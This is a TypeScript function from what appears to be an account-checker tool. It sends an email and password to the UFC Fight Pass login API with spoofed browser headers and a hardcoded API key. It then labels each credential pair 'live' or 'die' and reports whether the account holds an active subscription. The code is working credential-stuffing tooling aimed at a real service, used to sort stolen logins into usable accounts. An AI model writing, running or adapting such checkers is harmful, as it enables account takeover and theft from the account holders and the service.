import axios from 'axios';
import { randomUserAgent } from '../checkers/utils';

export async function checkUfc(email: string, password: string): Promise<{ status: 'live' | 'die' | 'error'; details?: any; message?: string }> {
  try {
    const response = await axios.post('https://dce-frontoffice.imggaming.com/api/v2/login', {
      id: email,
      secret: password
    }, {
      headers: {
        "accept": "application/json",
        "accept-encoding": "gzip, deflate, br",
        "app": "dice-id",
        "content-type": "application/json",
        "origin": "https://www.ufcfightpass.com",
        "referer": "https://www.ufcfightpass.com/login",
        "realm": "dce.ufc",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "x-api-key": "58515906-d4d7-4028-a66d-c4b5114a2804"
      },
      timeout: 10000,
      validateStatus: () => true
    });

    if (response.status === 201 || response.status === 200) {
      const authorisations = response.data?.authorisations || [];
      const hasActiveSub = authorisations.length > 0;
      
      return { 
        status: 'live', 
        message: hasActiveSub ? 'Active Subscription' : 'No Subscription',
        details: {
          subscription: hasActiveSub ? 'ACTIVE' : 'INACTIVE',
          authorisations: authorisations.map((auth: any) => auth.type)
        }
      };
    } else if (response.status === 401) {
      return { status: 'die', message: 'Invalid credentials' };
    } else {
      return { status: 'die', message: `Login failed: ${response.status}` };
    }
  } catch (error: any) {
    return { status: 'error', message: error.message };
  }
}
